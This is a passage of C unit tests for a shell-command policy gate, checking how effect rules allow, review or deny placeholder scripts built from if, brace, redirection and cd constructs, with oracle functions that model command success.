          CHECK(effect.status ==
                (unguarded ? SG_EFFECT_UNKNOWN : SG_EFFECT_NO_MATCH));
          if (unguarded)
            CHECK(effect.verdict == SG_VERDICT_DENY && effect.rule_id == 124);
        }
    CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
    st_policy_free(verify);
  }
  st_policy_free(target);
}

/* Interpret a fixed family of nested scripts for each assignment of raw
 * return statuses, independently of the CFG and its connector routing. */
static bool oracle_nested_if(unsigned shape, unsigned op, unsigned guards,
                             unsigned invert, bool has_else) {
  enum { A = 1u, B = 2u, C = 4u, D = 8u, E = 16u, F = 32u };
  for (unsigned raw = 0; raw < 64; ++raw) {
    unsigned used = shape == 2 ? 0u : A;
    unsigned outer = 0, inner = 0;
    bool a_ok = (raw & A) != 0;
    bool use_inner = shape == 2 || (shape == 0 ? a_ok : !a_ok);
    bool inner_ok = false;
    if (use_inner) {
      inner = raw & B ? C : has_else ? D : 0u;
      used |= B | inner;
      inner_ok = (!inner || (raw & inner) != 0) ^ ((invert & 1u) != 0);
    }
    bool status;
    if (shape == 2)
      outer = inner_ok ? A : E;
    else if (shape == 3)
      outer = a_ok ? E : inner_ok ? F : 0;
    else if (!use_inner)
      outer = E;
    used |= outer;
    status = shape <= 1 && use_inner ? inner_ok : !outer || (raw & outer) != 0;
    status ^= (invert & 2u) != 0;
    if (oracle_runs(op, status) && !(raw & used & guards))
      return true;
  }
  return false;
}

static void test_prior_success_nested_if(sg_gate_t *gate) {
  static const char *names[] = {"stage_a", "stage_b", "stage_c",
                                "stage_d", "stage_e", "stage_f"};
  static const char *ops[] = {";", "&&", "||"};
  static const char *shapes[] = {
      "%sif stage_a; then %s; else stage_e; fi %s deploy",
      "%sif stage_a; then stage_e; else %s; fi %s deploy",
      "%sif %s; then stage_a; else stage_e; fi %s deploy",
      "%sif stage_a; then stage_e; elif %s; then stage_f; fi %s deploy",
  };
  static const unsigned masks[] = {0, 1, 2, 4, 8, 24, 55, 63};
  st_policy_t *target = command_policy("deploy");
  for (size_t g = 0; g < sizeof masks / sizeof masks[0]; ++g) {
    st_policy_t *verify = command_policy("irrelevant");
    for (unsigned i = 0; i < 6; ++i)
      if (masks[g] & (1u << i))
        add_command_pattern(verify, names[i]);
    sg_effect_rule_t rule = {
        .id = 125,
        .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = target},
        .second = {.kind = SG_EFFECT_COMMAND, .owner_policy = verify},
        .outcome = SG_VERDICT_DENY,
        .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
    };
    CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
    for (unsigned shape = 0; shape < 4; ++shape)
      for (unsigned has_else = 0; has_else < 2; ++has_else)
        for (unsigned op = 0; op < 3; ++op)
          for (unsigned invert = 0; invert < 4; ++invert) {
            char inner[96], source[192];
            int len = snprintf(
                inner, sizeof inner, "%sif stage_b; then stage_c; %sfi",
                invert & 1u ? "! " : "", has_else ? "else stage_d; " : "");
            CHECK(len > 0 && (size_t)len < sizeof inner);
            len = snprintf(source, sizeof source, shapes[shape],
                           invert & 2u ? "! " : "", inner, ops[op]);
            CHECK(len > 0 && (size_t)len < sizeof source);
            CHECK(shell_dep_graph_parse(source, (size_t)len, "/project", NULL,
                                        &graph) == SHELL_DEP_OK);
            if (g == 0) {
              shell_flow_graph_t flow;
              CHECK(shell_dep_graph_validate(&graph).valid);
              if (!shell_flow_graph_build(&graph, &flow)) {
                fprintf(stderr, "Expected nested CFG: %s\n", source);
                exit(EXIT_FAILURE);
              }
            }
            sg_effect_result_t effect;
            CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK,
                                           &effect) == SG_OK);
            bool unguarded =
                oracle_nested_if(shape, op, masks[g], invert, has_else != 0);
            CHECK(effect.status ==
                  (unguarded ? SG_EFFECT_UNKNOWN : SG_EFFECT_NO_MATCH));
            if (unguarded)
              CHECK(effect.verdict == SG_VERDICT_DENY && effect.rule_id == 125);
          }
    CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
    st_policy_free(verify);
  }
  st_policy_free(target);
}

/* A concrete status oracle for ordinary brace lists and brace lists used
 * as a conditional branch. Run only on modeled outcomes, not via a shell. */
static bool oracle_brace(unsigned body_op, unsigned post_op, unsigned guards,
                         unsigned invert, bool conditional, bool redirected) {
  for (unsigned raw = 0; raw < (redirected ? 16u : 8u); ++raw) {
    unsigned used = conditional ? 4u : 0u;
    bool status;
    if (conditional && !(raw & 4u)) {
      status = true; /* No arm selected. */
    } else if (redirected && !(raw & 8u)) {
      status = false; /* Setup failed; no body command was invoked. */
    } else {
      used |= 1u;
      status = ((raw & 1u) != 0) ^ ((invert & 1u) != 0);
      if (oracle_runs(body_op, status)) {
        used |= 2u;
        status = (raw & 2u) != 0;
      }
      status ^= (invert & 2u) != 0;
    }
    if (oracle_runs(post_op, status) && !(raw & guards & used))
      return true;
  }
  return false;
}

static void test_prior_success_brace(sg_gate_t *gate) {
  static const char *names[] = {"stage_a", "stage_b", "stage_c"};
  static const char *ops[] = {";", "&&", "||"};
  st_policy_t *target = command_policy("deploy");
  for (unsigned guards = 0; guards < 8; ++guards) {
    st_policy_t *verify = command_policy("irrelevant");
    for (unsigned i = 0; i < 3; ++i)
      if (guards & (1u << i))
        add_command_pattern(verify, names[i]);
    sg_effect_rule_t rule = {
        .id = 126,
        .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = target},
        .second = {.kind = SG_EFFECT_COMMAND, .owner_policy = verify},
        .outcome = SG_VERDICT_DENY,
        .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS,
    };
    CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
    for (unsigned body = 0; body < 3; ++body)
      for (unsigned post = 0; post < 3; ++post)
        for (unsigned invert = 0; invert < 4; ++invert)
          for (unsigned form = 0; form < 6; ++form) {
            static const char *redirects[] = {"", " >log <config",
                                              " <config >log"};
            bool branch = (form & 1u) != 0;
            unsigned redirect = form / 2u;
            char source[128];
            int len = snprintf(source, sizeof source,
                               "%s%s{ %sstage_a %s stage_b; }%s%s %s deploy",
                               branch ? "if stage_c; then " : "",
                               invert & 2u ? "! " : "", invert & 1u ? "! " : "",
                               ops[body], redirects[redirect],
                               branch ? "; fi" : "", ops[post]);
            CHECK(len > 0 && (size_t)len < sizeof source);
            CHECK(shell_dep_graph_parse(source, (size_t)len, "/project", NULL,
                                        &graph) == SHELL_DEP_OK);
            if (!guards) {
              shell_flow_graph_t flow;
              CHECK(shell_dep_graph_validate(&graph).valid);
              if (!shell_flow_graph_build(&graph, &flow)) {
                fprintf(stderr, "Expected brace CFG: %s\n", source);
                exit(EXIT_FAILURE);
              }
            }
            sg_effect_result_t effect;
            CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK,
                                           &effect) == SG_OK);
            bool unguarded =
                oracle_brace(body, post, guards, invert, branch, redirect != 0);
            CHECK(effect.status ==
                  (unguarded ? SG_EFFECT_UNKNOWN : SG_EFFECT_NO_MATCH));
            if (unguarded)
              CHECK(effect.verdict == SG_VERDICT_DENY && effect.rule_id == 126);
          }
    CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
    st_policy_free(verify);
  }
  st_policy_free(target);
}

static void test_compound_setup_effects(sg_gate_t *gate) {
  sg_effect_rule_t out = {
      .id = 127,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_FILE_OUTPUT,
                .path = "/project/log",
                .path_length = sizeof "/project/log" - 1},
  };
  CHECK(sg_gate_set_effect_rules(gate, &out, 1) == SG_OK);
  check(gate, "{ inspect; } >log <config || recover", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 127);
  check(gate, "{ inspect; } <config >log || recover", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 127);
  check(gate, "if probe; then inspect; fi >log <config || recover",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 127);
  check(gate, "if probe; then inspect; fi <config >log || recover",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 127);
  CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
}

static void test_repeated_verifier(sg_gate_t *gate) {
  st_policy_t *verify = command_policy("verify");
  st_policy_t *unrelated = command_policy("unrelated");
  st_policy_t *deploy = command_policy("deploy");
  st_policy_t *inspect = command_policy("inspect");
  st_policy_t *missing = command_policy("missing");
  sg_effect_rule_t rules[3] = {
      {.id = 210,
       .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = deploy},
       .second = {.kind = SG_EFFECT_COMMAND, .owner_policy = verify},
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS},
  };
  rules[1] = rules[2] = rules[0];
  rules[1].id = 211;
  rules[2].id = 212;
  rules[1].first.owner_policy = inspect;
  rules[2].first.owner_policy = inspect;
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check(gate, "if probe; then verify; else verify; fi && deploy; inspect",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 211);
  check(gate, "{ verify && inspect; } && deploy", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "deploy; inspect", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 210);

  /* A different verifier must cut a different set, even for the same
   * target. Run again with the same gate to catch state escaping a call. */
  rules[1].first.owner_policy = deploy;
  rules[1].second.owner_policy = unrelated;
  rules[2].first.owner_policy = missing;
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check(gate, "verify && deploy", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 211);
  check(gate, "verify && inspect", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
  st_policy_free(missing);
  st_policy_free(inspect);
  st_policy_free(deploy);
  st_policy_free(unrelated);
  st_policy_free(verify);
}

static void test_many_rules(sg_gate_t *gate) {
  static sg_effect_rule_t rules[5000];
  for (size_t i = 0; i < sizeof(rules) / sizeof(*rules); ++i)
    rules[i] = (sg_effect_rule_t){.id = i + 1,
                                  .outcome = SG_VERDICT_REVIEW,
                                  .first = {.kind = SG_EFFECT_FILE_OUTPUT,
                                            .path = "/project/other",
                                            .path_length = 14}};
  rules[4999].outcome = SG_VERDICT_DENY;
  rules[4999].first.path = "/project/value";
  CHECK(sg_gate_set_effect_rules(gate, rules, 5000) == SG_OK);
  check(gate, "echo x >value", SG_EFFECT_MATCH, SG_VERDICT_DENY, 5000);
  check(gate, "echo x >third", SG_EFFECT_NO_MATCH, 0, 0);
}

static void test_effect_outside_argv_stop(sg_gate_t *gate) {
  st_policy_t *allow = command_policy("echo first");
  CHECK(sg_gate_add_policy_borrowed(gate, allow, SG_VERDICT_ALLOW) == SG_OK);
  CHECK(sg_gate_set_stop_mode(gate, SG_STOP_FIRST_PASS) == SG_OK);
  sg_effect_rule_t rule = {.id = 70,
                           .outcome = SG_VERDICT_DENY,
                           .first = {.kind = SG_EFFECT_FILE_OUTPUT,
                                     .path = "/project/protected",
                                     .path_length = 18}};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "echo first; echo x >protected", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        70);
  CHECK(result.short_circuited && result.subcommand_count == 1);
  CHECK(result.subcommands[0].verdict == SG_VERDICT_ALLOW);
  sg_deciding_policy_t origin = sg_result_deciding_policy(&result);
  CHECK(origin.kind == SG_DECIDING_POLICY_EFFECT &&
        origin.effect_rule_id == 70);
  CHECK(sg_gate_set_stop_mode(gate, SG_EVAL_ALL) == SG_OK);
  sg_gate_remove_policy(gate, 2);
  st_policy_free(allow);
}

static void test_work_limit(sg_gate_t *gate) {
  static sg_effect_rule_t rules[5000];
  for (size_t i = 0; i < sizeof(rules) / sizeof(*rules); ++i)
    rules[i] =
        (sg_effect_rule_t){.id = i + 1,
                           .outcome = SG_VERDICT_DENY,
                           .first = {.kind = SG_EFFECT_FILE_READ},
                           .second = {.kind = SG_EFFECT_FILE_OUTPUT},
                           .join = SG_EFFECT_JOIN_OWNER | SG_EFFECT_JOIN_FILE};
  CHECK(sg_gate_set_effect_rules(gate, rules, 5000) == SG_OK);
  const char *src =
      "cat <a >b; cat <a >b; cat <a >b; cat <a >b; cat <a >b; cat <a >b;"
      "cat <a >b; cat <a >b; cat <a >b; cat <a >b; cat <a >b; cat <a >b;"
      "cat <a >b; cat <a >b; cat <a >b; cat <a >b; cat <a >b; cat <a >b;";
  size_t n = strlen(src);
  CHECK(shell_dep_graph_parse(src, n, "/project", NULL, &graph) ==
        SHELL_DEP_OK);
  sg_effect_result_t effect;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &effect) ==
        SG_ERR_TRUNC);
  CHECK(effect.status == SG_EFFECT_NOT_EVALUATED);

  size_t size = sg_gate_evaluate_size_hint(n);
  char *buffer = malloc(size);
  CHECK(buffer);
  CHECK(sg_gate_evaluate(gate, src, n, buffer, size, &result) == SG_ERR_TRUNC);
  CHECK(result.effect.status == SG_EFFECT_NOT_EVALUATED);
  CHECK(result.truncated && result.verdict == SG_VERDICT_UNDETERMINED);
  free(buffer);
}

static void test_output_tie(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  st_policy_t *command = command_policy("echo x");
  st_policy_set_user_data(command, gate);
  CHECK(sg_gate_add_policy_borrowed(gate, command, SG_VERDICT_REVIEW) == SG_OK);
  CHECK(sg_gate_add_policy_borrowed(gate, command, SG_VERDICT_ALLOW) == SG_OK);
  CHECK(sg_gate_add_output(gate, 2, NULL, 0) == SG_OK);
  CHECK(sg_gate_add_output(gate, 3, NULL, 0) == SG_OK);
  sg_effect_rule_t rule = {.id = 90,
                           .outcome = SG_VERDICT_REVIEW,
                           .first = {.kind = SG_EFFECT_FILE_OUTPUT}};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "echo x >file", SG_EFFECT_MATCH, SG_VERDICT_REVIEW, 90);
  CHECK(result.output_count == 2);
  CHECK(result.outputs[0].user_data == gate);
  CHECK(result.outputs[1].user_data == NULL &&
        result.outputs[1].policy == UINT32_MAX);
  CHECK(result.deciding_user_data == NULL);
  sg_deciding_policy_t origin = sg_result_deciding_policy(&result);
  CHECK(origin.kind == SG_DECIDING_POLICY_COMMAND &&
        origin.command_policy_index == 2);
  sg_gate_free(gate);
  st_policy_free(command);
}

static void eval_for_deciding_policy(sg_gate_t *gate, const char *source,
                                     sg_verdict_t verdict) {
  size_t len = strlen(source);
  size_t size = sg_gate_evaluate_size_hint(len);
  char *buffer = malloc(size);
  CHECK(buffer);
  CHECK(sg_gate_evaluate(gate, source, len, buffer, size, &result) == SG_OK);
  CHECK(result.verdict == verdict);
  free(buffer);
}

static void test_deciding_policy(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *first = command_policy("echo x");
  st_policy_t *second = command_policy("echo x");
  CHECK(sg_gate_add_policy_borrowed(gate, first, SG_VERDICT_REVIEW) == SG_OK);
  CHECK(sg_gate_add_policy_borrowed(gate, second, SG_VERDICT_REVIEW) == SG_OK);
  CHECK(sg_gate_add_output(gate, 2, NULL, 0) == SG_OK);
  CHECK(sg_gate_add_output(gate, 3, NULL, 0) == SG_OK);
  eval_for_deciding_policy(gate, "echo x", SG_VERDICT_REVIEW);
  CHECK(result.outputs[0].policy == 2 && result.outputs[1].policy == 3);
  CHECK(result.deciding_user_data == NULL);
  sg_deciding_policy_t origin = sg_result_deciding_policy(&result);
  CHECK(origin.kind == SG_DECIDING_POLICY_COMMAND);
  CHECK(origin.command_policy_index == 2 || origin.command_policy_index == 3);

  sg_effect_rule_t rules[] = {
      {.id = 0,
       .outcome = SG_VERDICT_DENY,
       .first = {.kind = SG_EFFECT_FILE_OUTPUT}},
      {.id = 8,
       .outcome = SG_VERDICT_DENY,
       .first = {.kind = SG_EFFECT_FILE_OUTPUT}},
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 1) == SG_OK);
  check(gate, "echo x >file", SG_EFFECT_MATCH, SG_VERDICT_DENY, 0);
  origin = sg_result_deciding_policy(&result);
  CHECK(origin.kind == SG_DECIDING_POLICY_EFFECT && origin.effect_rule_id == 0);

  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  eval_for_deciding_policy(gate, "echo x >file", SG_VERDICT_DENY);
  origin = sg_result_deciding_policy(&result);
  CHECK(origin.kind == SG_DECIDING_POLICY_EFFECT);
  CHECK(origin.effect_rule_id == 0 || origin.effect_rule_id == 8);
  CHECK(origin.effect_rule_id == result.effect.rule_id);

  CHECK(sg_gate_add_policy_borrowed(gate, first, SG_VERDICT_DENY) == SG_OK);
  CHECK(sg_gate_add_output(gate, 4, NULL, 0) == SG_OK);
  rules[0].outcome = SG_VERDICT_REVIEW;
  CHECK(sg_gate_set_effect_rules(gate, rules, 1) == SG_OK);
  eval_for_deciding_policy(gate, "echo x >file", SG_VERDICT_DENY);
  CHECK(result.effect.status == SG_EFFECT_MATCH &&
        result.effect.verdict == SG_VERDICT_REVIEW);
  origin = sg_result_deciding_policy(&result);
  CHECK(origin.kind == SG_DECIDING_POLICY_COMMAND &&
        origin.command_policy_index == 4);

  CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
  eval_for_deciding_policy(gate, "unmatched", SG_VERDICT_UNDETERMINED);
  CHECK(sg_result_deciding_policy(&result).kind == SG_DECIDING_POLICY_NONE);
  CHECK(sg_gate_set_reject_mask(gate, SHELL_FEAT_PIPELINE) == SG_OK);
  eval_for_deciding_policy(gate, "echo x | echo x", SG_VERDICT_REJECT);
  CHECK(sg_result_deciding_policy(&result).kind == SG_DECIDING_POLICY_NONE);
  sg_gate_free(gate);
  st_policy_free(second);
  st_policy_free(first);
}

static shell_expand_status_t
effect_resolve_word(const shell_expand_word_request_t *request,
                    const char **argv, size_t *length, void *context) {
  unsigned *calls = context;
  CHECK(request->purpose == SHELL_EXPAND_WORD_ARGUMENT);
  CHECK(request->word_length == 8);
  CHECK(!memcmp(request->source + request->word_offset, "\"$value\"", 8));
  ++*calls;
  *argv = "6:marked,";
  *length = sizeof("6:marked,") - 1;
  return SHELL_EXPAND_RESOLVED;
}

static void test_effect_argument_view(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *selector = command_policy("echo marked");
  sg_effect_rule_t rule = {
      .id = 701,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_FILE_OUTPUT, .owner_policy = selector}};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  const char source[] = "echo \"$value\" >out";
  size_t n = sizeof(source) - 1;
  size_t size = sg_gate_evaluate_size_hint(n);
  char *buffer = malloc(size);
  CHECK(buffer);
  CHECK(sg_gate_evaluate(gate, source, n, buffer, size, &result) == SG_OK);
  CHECK(result.effect.status == SG_EFFECT_UNKNOWN);
  CHECK(result.effect.verdict == SG_VERDICT_REVIEW);
  unsigned calls = 0;
  CHECK(sg_gate_set_expand_word_netargv(gate, effect_resolve_word, &calls) ==
        SG_OK);
  CHECK(sg_gate_evaluate(gate, source, n, buffer, size, &result) == SG_OK);
  CHECK(calls == 1 && result.effect.status == SG_EFFECT_MATCH);
  CHECK(result.effect.rule_id == rule.id && result.verdict == SG_VERDICT_DENY);

  /* The borrowed entry point has no application-supplied argument view. */
  CHECK(shell_dep_graph_parse(source, n, "/project", NULL, &graph) ==
        SHELL_DEP_OK);
  sg_effect_result_t borrowed;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &borrowed) ==
        SG_OK);
  CHECK(borrowed.status == SG_EFFECT_UNKNOWN && calls == 1);
  CHECK(borrowed.verdict == SG_VERDICT_REVIEW);

  free(buffer);
  sg_gate_free(gate);
  st_policy_free(selector);
}

static void test_occurrence_local_effect_arguments(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *selector = command_policy("echo second");
  sg_effect_rule_t rule = {
      .id = 703,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = selector}};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  const char source[] = "for x in first second; do echo \"$x\"; done";
  size_t size = sg_gate_evaluate_size_hint(sizeof(source) - 1);
  char *buffer = malloc(size);
  CHECK(buffer);
  CHECK(sg_gate_evaluate(gate, source, sizeof(source) - 1, buffer, size,
                         &result) == SG_OK);
  CHECK(result.subcommand_count == 2);
  CHECK(result.effect.status == SG_EFFECT_MATCH);
  CHECK(result.effect.rule_id == rule.id);
  CHECK(strcmp(result.subcommands[0].netargv, "4:echo,5:first,") == 0);
  CHECK(strcmp(result.subcommands[1].netargv, "4:echo,6:second,") == 0);

  free(buffer);
  sg_gate_free(gate);
  st_policy_free(selector);
}

typedef struct {
  const char *argv;
  unsigned calls;
  size_t binary_length;
} field_resolution_t;

static shell_expand_status_t
resolve_effect_fields(const shell_expand_word_request_t *request,
                      const char **argv, size_t *length, void *context) {
  field_resolution_t *fields = context;
  CHECK(request->purpose == SHELL_EXPAND_WORD_ARGUMENT);
  CHECK(request->word_length == 7);
  CHECK(!memcmp(request->source + request->word_offset, "$fields", 7));
  ++fields->calls;
  *argv = fields->argv;
  *length = fields->binary_length ? fields->binary_length
                                  : (fields->argv ? strlen(fields->argv) : 0);
  return SHELL_EXPAND_RESOLVED;
}

static void test_invocation_cwd_file_tree(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("clean_fixture *");
  add_command_pattern(commands, "cd ./job");
  add_command_pattern(commands, "false");
  st_policy_t *shape = command_policy("clean_fixture *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  const sg_effect_operand_model_t selection = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("clean_fixture"),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 7045,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_IN_CWD_TREE,
                .owner_policy = shape,
                .operand_model = &selection},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "clean_fixture .", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cd ./job && clean_fixture ./build", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cd ./job && clean_fixture /project/build", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 7045);
  check(gate, "cd ./job && clean_fixture /project/job-extra/build",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 7045);
  check(gate, "cd ./job; clean_fixture /project/job/build", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 7045);
  check(gate, "cd ./job && clean_fixture ../build", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 7045);
  check(gate, "false && clean_fixture /other", SG_EFFECT_NO_MATCH, 0, 0);
  rule.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "cd ./job && clean_fixture /project/build", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 7045);
  check(gate, "cd ./job; clean_fixture /project/job/build", SG_EFFECT_NO_MATCH,
        0, 0);
  rule.first.path = "/project";
  rule.first.path_length = sizeof("/project") - 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(shape);
  st_policy_free(commands);
}

static void test_invocation_cwd_tail_tree(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("clean_batch -- * *");
  add_command_pattern(commands, "clean_batch --");
  add_command_pattern(commands, "cd ./job");
  st_policy_t *shape = command_policy("clean_batch -- * *");
  add_command_pattern(shape, "clean_batch --");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  const sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("clean_batch"),
      .argument = 2,
  };
  sg_effect_rule_t rule = {
      .id = 7046,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_PATH_TAIL_IN_CWD_TREE,
                .owner_policy = shape,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "cd ./job && clean_batch -- a /project/job/b", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "cd ./job && clean_batch -- a /project/b", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 7046);
  check(gate, "cd ./job && clean_batch -- ../a /project/b", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 7046);
  check(gate, "clean_batch -- ../a /project/b", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 7046);
  check(gate, "clean_batch --", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 7046);
  rule.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "cd ./job && clean_batch -- a /project/b", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 7046);
  check(gate, "cd ./job; clean_batch -- a /project/b", SG_EFFECT_NO_MATCH, 0,
        0);
  sg_gate_free(gate);
  st_policy_free(commands);
  st_policy_free(shape);
}

static void test_expanded_file_tree(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *shape = command_policy("archive_tool unpack * tail");
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("archive_tool"),
      .operand_prefix = OPERAND_TEXT("--output="),
      .argument = 2,
  };
  sg_effect_rule_t rule = {
      .id = 7044,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_IN_TREE,
                .path = "/project/stage",
                .path_length = sizeof("/project/stage") - 1u,
                .owner_policy = shape,
                .operand_model = &model},
  };
  const char source[] = "archive_tool $fields tail";
  size_t size = sg_gate_evaluate_size_hint(sizeof source - 1u);
  char *buffer = malloc(size);
  CHECK(buffer);
  field_resolution_t fields = {.argv = "6:unpack,16:--output=stage/x,"};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_effect_fields, &fields) ==
        SG_OK);
  CHECK(sg_gate_evaluate(gate, source, sizeof source - 1u, buffer, size,
                         &result) == SG_OK);
  CHECK(result.effect.status == SG_EFFECT_NO_MATCH);
  fields.argv = "6:unpack,20:--output=elsewhere/x,";
  CHECK(sg_gate_evaluate(gate, source, sizeof source - 1u, buffer, size,
                         &result) == SG_OK);
  CHECK(result.effect.status == SG_EFFECT_MATCH &&
        result.effect.rule_id == rule.id && fields.calls == 2);
  free(buffer);
  sg_gate_free(gate);
  st_policy_free(shape);
}

static void test_declared_expanded_operand(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *shape = command_policy("archive_tool unpack * tail");
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("archive_tool"),
      .operand_prefix = OPERAND_TEXT("--output="),
      .argument = 2,
  };
  sg_effect_rule_t rule = {
      .id = 702,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_IS,
                .path = "/project/stage",
                .path_length = sizeof("/project/stage") - 1,
                .owner_policy = shape,
                .operand_model = &model},
  };
  const char split[] = "archive_tool $fields tail";
  const char composed[] = "archive''_tool $fields tail";
  const char erased[] = "archive_tool $fields unpack --output=elsewhere tail";
  size_t size = sg_gate_evaluate_size_hint(sizeof(erased) - 1);
  char *buffer = malloc(size);
  CHECK(buffer);
  field_resolution_t fields = {0};
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_effect_fields, &fields) ==
        SG_OK);
  for (unsigned from_end = 0; from_end < 2; ++from_end) {
    model.from_end = from_end != 0;
    model.argument = from_end ? 1 : 2;
    sg_effect_rule_t combined[] = {rule, rule};
    /* Test the same resolved argv through two rules in one evaluation.
     * The first computes a shape proof but its different path cannot match. */
    combined[0].id = rule.id - 1u;
    combined[0].action = SG_EFFECT_DENY_IF;
    combined[0].first.kind = SG_EFFECT_COMMAND_FILE_OPERAND;
    combined[0].first.path = "/project/not-stage";
    combined[0].first.path_length = sizeof("/project/not-stage") - 1u;
    CHECK(sg_gate_set_effect_rules(gate, combined, 2) == SG_OK);
    fields.argv = "6:unpack,14:--output=stage,";
